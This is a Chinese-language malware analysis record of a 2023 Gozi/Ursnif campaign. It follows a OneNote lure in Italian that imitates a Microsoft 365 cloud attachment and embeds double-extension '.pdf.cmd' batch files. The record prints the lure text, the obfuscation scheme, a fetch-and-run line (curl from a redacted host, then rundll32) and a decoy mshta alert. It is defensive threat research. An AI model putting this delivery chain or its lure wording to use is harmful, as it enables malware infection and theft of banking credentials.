# [sample] Windows_202303_Gozi_Ursnif_ItalianCloudOneNote_DualFakePDFCMD_CRMPath_d23a3348（意大利语 OneNote 云附件诱饵与双伪 PDF 批处理投递链）

* **攻击类型**：Windows OneNote 恶意载体投递与银行木马加载（OneNote Embedded Attachment · 仿冒 Office 365 云端附件双击诱饵 + 双扩展名 `.pdf.cmd` 批处理执行）
* **活跃时间与地区**：2023-03-31（MalwareBazaar 首次捕获） · 面向意大利语用户及欧洲企业网银环境 · 原始档案未披露具体感染数量与涉案金额
* **涉事软件与样本**：伪装载体 `redacted,file31.03.one`（MS-ONESTORE `.one` 容器，368,584 字节，文件头 `e4525c7b8cd8a74d`） · 恶意家族 `Gozi / Ursnif (ISFB)`（`Gozi-ItalianCloud-OneNote`） · 内嵌双伪 PDF 批处理：`VM_9510.pdf.cmd`（原始路径 `Z:\CRM\Prospects\2023-03\pdf\pr_03ZUOQ86.cmd`）与 `BR_2963.pdf.cmd`（原始路径 `Z:\CRM\Prospects\2023-03\pdf\pr_29GCOG44.cmd`） · 落地临时 DLL：`ztubwdpo.iwe` / `hbtoocp.mek` · 远程下载信道：硬编码外部 IP HTTP 端点（分析已脱敏） · 实样 SHA-256：`d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8`（MD5：`d65a06c31de62193049f182390f9e104`） · 原始加密归档 SHA-256：`8baae8534b0b899ee65f06e169e16ec66507739a00de2835a8e8f93e44c6d7a2` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gozi-ItalianCloud-OneNote_d23a3348b7e5_d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gozi-ItalianCloud-OneNote_d23a3348b7e5102b.one`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以无宏 OneNote 载体绕过边界拦截投递

* **行为序列与强迫交互**：
  1. 针对 Microsoft Office 禁用默认互联网 VBA 宏的防护趋势，攻击者改用无宏 `.one` 笔记本文件 `redacted,file31.03.one` 向意大利语目标投递。
  2. 内部嵌入的双伪 PDF 附件完整保留了黑产线索投放系统的本地工作路径 `Z:\CRM\Prospects\2023-03\pdf\...`，表明样本出自面向客户线索（Prospects）的自动化批量生产流程。
* **真实诱骗原话 / 界面文案**：原文未披露邮件投递正文话术。

#### 阶段 2：仿冒 Microsoft 365 云集成页面诱导双击“打开”

* **行为序列与强迫交互**：
  1. 受害者在 Microsoft OneNote 中打开 `.one` 文件后，页面以意大利语模仿 Microsoft Office 365 云同步提示，宣称文档包含云端附件，要求用户双击“apri（打开）”以接收附件。
  2. 诱饵画布下方同步伪造 Microsoft 2023 版权标识以强化官方可信度，从而诱导受害者双击内嵌的 `VM_9510.pdf.cmd` 或 `BR_2963.pdf.cmd`。
* **真实诱骗原话 / 界面文案**：

> **【OneNote 画布意大利语诱导文本（UTF-16LE 实测提取）】**
> * `"Rimani nel ritmo con l'integrazione di Microsoft Office 365 con Microsoft OneNote"`（通过 Microsoft Office 365 与 Microsoft OneNote 的集成保持同步）
> * `"Questo documento contiene allegati dal cloud, per riceverli fare doppio clic su \"apri\""`（此文档包含来自云端的附件，如需接收请双击“打开”）
> * `"Copyright 0 2023 Microsoft. Tutti i diritti riservati."`（版权所有 0 2023 Microsoft。保留所有权利。）

#### 阶段 3：`.pdf.cmd` 环境变量混淆拉取并加载木马 DLL

* **行为序列与强迫交互**：
  1. 受害者双击附件并确认 OneNote 打开警告后，`cmd.exe` 执行内嵌的 `.pdf.cmd` 批处理脚本；脚本通过 `start "" /min` 将自身最小化至后台隐藏窗口，并利用海量随机环境变量拼接与 `::` 注释干扰静态分析。
  2. 解码后的批处理调用 `curl -s --ssl-no-revoke --fail` 从远程 HTTP 端点拉取载荷保存为随机扩展名文件（`ztubwdpo.iwe` 或 `hbtoocp.mek`），随即使用 `rundll32 <文件名>,#7` 加载执行并删除临时文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段前置提示话术。

#### 阶段 4：弹出伪造云连接失败提示掩护 `Gozi/Ursnif` 驻留窃密

* **行为序列与强迫交互**：
  1. 在后台加载 `Gozi/Ursnif` 银行木马并注入浏览器进程实施欧洲网银 WebInject 窃密的同时，批处理末尾主动调用 `mshta` 弹出伪造错误警告框，向用户解释“无法连接到云端”，借此消除双击后未看到真实 PDF 附件的疑虑。
* **真实诱骗原话 / 界面文案**：

> **【批处理末段 `mshta` 伪造错误弹窗文案】**
> * `"Unable to connect to the cloud! Check your saved credentials and retry."`（无法连接到云端！请检查已保存的凭据并重试。）

---

### 真实样本静态逆向与代码对抗特征

* **OneNote 容器元数据与双扩展名批处理结构（实测提取自 `d23a3348...one`，368,584 字节）**：
  * 容器头部为标准 MS-ONESTORE 魔数 `e4525c7b8cd8a74d`，内置 3 张 PNG 图像及两段以 `@echo off` 开头的环境变量字符拼接批处理：
```text
Container Magic  : e4525c7b8cd8a74daeb15378d02996d3 (MS-ONESTORE .one)
Embedded Scripts : VM_9510.pdf.cmd (Z:\CRM\Prospects\2023-03\pdf\pr_03ZUOQ86.cmd)
                   BR_2963.pdf.cmd (Z:\CRM\Prospects\2023-03\pdf\pr_29GCOG44.cmd)
CMD Obfuscation  : @echo off + junk "::" comments + %VAR% single-char concatenation + start "" /min
Payload Staging  : curl -s --ssl-no-revoke --fail <redacted> --output <rand>.{iwe|mek} -> rundll32 ... ,#7 -> del
Decoy Mask Alert : mshta javascript:alert("Unable to connect to the cloud! Check your saved credentials and retry.");close();
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 OneNote 样本的静态分析档案）。
* **真实下载样本**：
  * **来源池与原始信息**：`live_malwarebazaar` · 原始样本名 `redacted,file31.03.one` · 捕获日期 `2023-03-31` · 家族 `Gozi`
  * **SHA-256（实样）**：`d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8`（MD5：`d65a06c31de62193049f182390f9e104`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gozi-ItalianCloud-OneNote_d23a3348b7e5_d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gozi-ItalianCloud-OneNote_d23a3348b7e5102b.one`
  * **本地历史归档样本路径**：[d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8.one](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d23a3348b7e5102b/d23a3348b7e5102bc1ef38c5de2236444a7479ca33ab1023334f1e924e8520c8.one)
